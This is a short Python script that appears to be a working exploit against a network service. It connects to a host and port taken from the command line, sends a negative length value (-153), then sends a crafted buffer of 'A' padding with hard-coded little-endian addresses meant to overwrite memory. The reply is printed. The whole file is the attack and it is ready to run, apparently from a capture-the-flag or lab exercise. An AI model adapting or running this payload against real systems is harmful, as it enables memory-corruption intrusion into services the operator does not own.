import sys
import struct
import socket

def read_until_close(sock):
    response = b""
    try:
        while True:
            data = sock.recv(1024)
            if not data:
                break
            response += data
    except socket.error as e:
        print(f"Socket error: {e}")
    
    return response

def main(argv):
    sock = socket.socket(socket.AF_INET)
    sock.connect((argv[1], int(argv[2])))

    sock.send(struct.pack("<i", -153))
    sock.send(bytes.fromhex("02000000") + b"A" * 87 + bytes.fromhex("f8970408") + b"A" * 4 + bytes.fromhex("647f3331"))
    
    sock.send(struct.pack("<i", 0))
    sock.send(b"")
    
    response = read_until_close(sock)
    print("Server Response:")
    print(response)

if __name__ == "__main__":
    main(sys.argv)
